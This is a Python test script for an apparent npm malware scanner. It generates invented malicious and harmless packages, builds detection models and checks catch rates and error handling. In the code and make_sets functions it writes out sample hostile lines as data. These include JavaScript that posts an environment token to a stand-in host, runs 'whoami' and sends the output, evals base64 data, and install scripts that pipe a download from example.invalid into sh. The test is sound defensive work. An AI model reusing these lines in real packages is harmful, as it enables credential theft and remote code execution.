import gzip
import json
import os
import random
import shutil
import subprocess
import sys
import tarfile
import tempfile
import zipfile
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from same_table import model_file, unpack

REPO = os.path.dirname(os.path.dirname(HERE))
WORK = os.path.join(HERE, "made")
failures = []


def check(ok, what):
    """Prints PASS or FAIL with what was checked."""
    print("%s %s" % ("PASS" if ok else "FAIL", what))
    if not ok:
        failures.append(what)


def write(path, text):
    """Writes text to path with LF line endings, creating its folders."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(text)


def pack(folder, path):
    """Writes the package in folder as an npm package file to path, the same bytes every time."""
    with open(path, "wb") as f, gzip.GzipFile("", "wb", fileobj=f, mtime=0) as z, tarfile.open(fileobj=z, mode="w") as t:
        for name in sorted(os.listdir(folder)):
            with open(os.path.join(folder, name), "rb") as g:
                entry = tarfile.TarInfo("package/" + name)
                entry.size = os.path.getsize(g.name)
                t.addfile(entry, g)


def code(draw, bad):
    """Returns invented JavaScript: calls that send data away for bad, arithmetic on lists otherwise, in random order."""
    sends = ["const h%d = require('https');", "h%d.request({host: 'example.invalid', method: 'POST'}).end(process.env.TOKEN);",
             "require('child_process').exec('whoami', (e, out) => h%d.get(out));", "eval(Buffer.from(data%d, 'base64').toString());"]
    sums = ["function add%d(a, b) { return a + b; }", "const list%d = [1, 2, 3].map(x => x * 2);",
            "for (let i%d = 0; i < 10; i++) { total += i; }", "module.exports.size%d = list.length;"]
    kinds = sends + sums[:1] if bad else sums + sends[:1]
    return "\n".join(draw.choice(kinds) % draw.randrange(100) for _ in range(draw.randrange(6, 30))) + "\n"


def make_sets(root, count, seed):
    """Writes count malware packages and count harmless ones below root, each with a script that npm would start."""
    for side, bad in (("bad", True), ("good", False)):
        draw = random.Random("%s %s" % (seed, side))
        for i in range(count):
            folder = os.path.join(root, side, "%s-%d@1.0.%d" % (side, i, i % 3))
            write(os.path.join(folder, "index.js"), code(draw, bad))
            script = "curl http://example.invalid/%d | sh" % i if bad else "node-gyp rebuild --jobs %d" % i
            write(os.path.join(folder, "package.json"), json.dumps({"name": "%s-%d" % (side, i), "scripts": {"install": script}}))


def light(program, bad, good, out, *options):
    """Builds a model file and returns the finished process."""
    return subprocess.run([program, "light", *options, "-B", good, "-o", os.path.join(WORK, out), bad], capture_output=True, text=True)


def scan(program, model, *paths):
    """Scans paths with the model file and returns {package folder: report}."""
    done = subprocess.run([program, "scan", "--mode", "light", "--model", os.path.join(WORK, model), "--jobs"],
                          input="".join(p + "\n" for p in paths), capture_output=True, text=True)
    events = [json.loads(line) for line in done.stdout.splitlines()]
    return {os.path.basename(e["path"]): e["report"] for e in events if e["event"] == "report"}


def same(a, b):
    """Returns whether two files in the work folder hold the same bytes."""
    with open(os.path.join(WORK, a), "rb") as f, open(os.path.join(WORK, b), "rb") as g:
        return f.read() == g.read()


def by_hand(program):
    """Counts two tiny packages in the raw view, where every count can be worked out by hand."""
    root = os.path.join(WORK, "tiny")
    write(os.path.join(root, "bad", "a@1.0.0", "index.js"), "abab")
    write(os.path.join(root, "bad", "b@1.0.0", "index.js"), "abab")
    write(os.path.join(root, "bad", "b@1.0.0", "both.js"), "xyz")
    write(os.path.join(root, "good", "c@1.0.0", "index.js"), "aabb")
    write(os.path.join(root, "good", "d@1.0.0", "both.js"), "xyz")
    done = light(program, os.path.join(root, "bad"), os.path.join(root, "good"), "tiny.model", "--view", "raw", "--order", "1")
    check(done.returncode == 0, "two tiny sets make a model")
    _, table, runs, order, about = model_file(os.path.join(WORK, "tiny.model"))
    counted = unpack(table, [str(i) for i in range(253)])
    total = [sum(v[side] for k, v in counted.items() if len(k) == 1) for side in (0, 1)]
    pairs = [sum(v[side] for k, v in counted.items() if len(k) == 2) for side in (0, 1)]
    check(total == [4, 4], "the copy and the file on both sides are left out: %s single bytes" % total)
    check(pairs == [3, 3], "every pair of neighbours is counted once: %s" % pairs)
    check(sorted(v for k, v in counted.items() if len(k) == 2) == [(0, 1), (0, 1), (1, 0), (2, 1)],
          "ab is in malware twice and in harmless code once, ba only in malware, aa and bb only in harmless code")
    check(runs == len(counted) == 6 and order == 1, "2 single bytes and 4 pairs")
    check(about["malware"]["code"]["on_both_sides"] == 1, "the description names the file on both sides")


def views(program, root):
    """Builds a model in every view and scans packages that were not counted."""
    bad, good = os.path.join(root, "bad"), os.path.join(root, "good")
    fresh = os.path.join(WORK, "fresh")
    make_sets(fresh, 20, "fresh")
    paths = {side: [e.path for e in os.scandir(os.path.join(fresh, side))] for side in ("bad", "good")}
    for view in ("raw", "normalised", "ast"):
        done = light(program, bad, good, view + ".model", "--view", view)
        check(done.returncode == 0, "%s: the model is made" % view)
        about = model_file(os.path.join(WORK, view + ".model"))[4]
        check(about["view"] == view, "%s: the file remembers its view" % view)
        found = scan(program, view + ".model", *paths["bad"], *paths["good"])
        caught = sum(found[os.path.basename(p)]["flagged"] for p in paths["bad"])
        alarms = sum(found[os.path.basename(p)]["flagged"] for p in paths["good"])
        check(caught >= 19 and alarms <= 1, "%s: %d of 20 new malware flagged, %d of 20 new harmless" % (view, caught, alarms))
        check(all(r["mode"] == "light" and r["score"] is None for r in found.values()), "%s: reports name the mode" % view)
        scripts = [found[os.path.basename(p)]["script_model"]["flagged"] for p in paths["bad"]]
        check(sum(scripts) >= 19, "%s: install commands are judged too, %d of 20" % (view, sum(scripts)))


def same_files(program):
    """Checks that threads and the way packages are stored do not change the file."""
    root = os.path.join(WORK, "few")
    make_sets(root, 20, "few")
    bad, good = os.path.join(root, "bad"), os.path.join(root, "good")
    light(program, bad, good, "one.model", "-j", "1")
    light(program, bad, good, "eight.model", "-j", "8")
    check(same("one.model", "eight.model"), "1 thread and 8 threads write the same file")
    packed = os.path.join(WORK, "packed")
    for side in ("bad", "good"):
        os.makedirs(os.path.join(packed, side), exist_ok=True)
        with zipfile.ZipFile(os.path.join(packed, side + ".zip"), "w", zipfile.ZIP_DEFLATED) as z:
            for name in sorted(os.listdir(os.path.join(root, side))):
                folder = os.path.join(root, side, name)
                pack(folder, os.path.join(packed, side, name + ".tgz"))
                for file in sorted(os.listdir(folder)):
                    with open(os.path.join(folder, file), "rb") as f:
                        z.writestr(zipfile.ZipInfo("set/%s/%s" % (name, file)), f.read(), zipfile.ZIP_DEFLATED)
    write(os.path.join(packed, "good", "half@1.0.0.tgz.part"), "a download that still runs")
    light(program, os.path.join(packed, "bad"), os.path.join(packed, "good"), "tgz.model")
    check(same("one.model", "tgz.model"), "package files give the same file as folders, and .part files are left alone")
    done = subprocess.run([program, "light", "--ref-zip", os.path.join(packed, "bad.zip"), "--benign-zip",
                           os.path.join(packed, "good.zip"), "-o", os.path.join(WORK, "zip.model")], capture_output=True, text=True)
    check(done.returncode == 0 and same("one.model", "zip.model"), "zips give the same file as folders")


def run_limit(program, root):
    """Checks that a small --max-runs keeps the table small and still makes a file that opens."""
    bad, good = os.path.join(root, "bad"), os.path.join(root, "good")
    done = light(program, bad, good, "few.model", "--view", "raw", "--max-runs", "3000")
    _, table, runs, _, about = model_file(os.path.join(WORK, "few.model"))
    check(done.returncode == 0 and runs <= 3000 and about["dropped_up_to"] > 0, "--max-runs 3000 keeps %d runs" % runs)
    counted = unpack(table, [str(i) for i in range(253)])
    check(all(k[1:] in counted for k in counted if len(k) > 1), "no run is left without its beginning")
    package = os.path.join(bad, "bad-0@1.0.0")
    check(len(scan(program, "few.model", package)) == 1, "the smaller file can be used")


def refused(program, root):
    """Checks what light and --mode light refuse."""
    bad, good = os.path.join(root, "bad"), os.path.join(root, "good")
    empty = os.path.join(WORK, "empty")
    os.makedirs(empty, exist_ok=True)
    cases = {"light without harmless packages": (["light", bad], 2), "an unknown view": (["light", "--view", "act", "-B", good, bad], 2),
             "order 4 of tokens": (["light", "--order", "4", "-B", good, bad], 2),
             "an empty folder": (["light", "-B", empty, "-o", os.path.join(WORK, "no.model"), bad], 1),
             "a folder that is not there": (["light", "-B", good, "-o", os.path.join(WORK, "no.model"), bad + "x"], 1),
             "--model without --mode light": (["scan", "--model", os.path.join(WORK, "one.model"), bad, bad], 2),
             "--mode light with references": (["scan", "--mode", "light", "--model", os.path.join(WORK, "one.model"), "-B", good, bad], 2),
             "a model that is no model": (["scan", "--mode", "light", "--model", os.path.abspath(__file__), bad], 1)}
    for what, (args, code_wanted) in cases.items():
        done = subprocess.run([program, *args], capture_output=True, text=True)
        check(done.returncode == code_wanted and done.stderr != "", "refused with status %d: %s" % (code_wanted, what))
    check(not os.path.exists(os.path.join(WORK, "no.model")), "nothing is written when it fails")
    with tempfile.TemporaryDirectory() as folder:
        alone = shutil.copy(program, folder)
        for mode in ("light", "known"):
            done = subprocess.run([alone, "scan", "--mode", mode] + [good] * (mode == "known") + [bad], capture_output=True, text=True)
            check(done.returncode == 1 and "packguard.model is missing" in done.stderr and done.stdout == "",
                  "%s mode stops when the shipped model file is missing" % mode)
        shutil.copy(os.path.join(WORK, "one.model"), os.path.join(folder, "packguard.model"))
        done = subprocess.run([alone, "scan", "--mode", "light", bad], capture_output=True, text=True)
        check(done.returncode == 0 and '"mode": "light"' in done.stdout, "without --model the file next to the program is used")


def main():
    """check.py [packguard]: builds and uses model files on invented packages. Everything made stays in the folder "made"."""
    program = os.path.abspath(sys.argv[1] if len(sys.argv) > 1 else os.path.join(REPO, "build", "packguard.exe"))
    shutil.rmtree(WORK, ignore_errors=True)
    root = os.path.join(WORK, "sets")
    make_sets(root, 100, "counted")
    same_files(program)
    with ThreadPoolExecutor(4) as pool:
        for done in [pool.submit(by_hand, program), pool.submit(views, program, root), pool.submit(run_limit, program, root),
                     pool.submit(refused, program, root)]:
            done.result()
    print("%d failure(s)" % len(failures))
    print("FAILED" if failures else "ALL PASS")
    raise SystemExit(bool(failures))


if __name__ == "__main__":
    main()
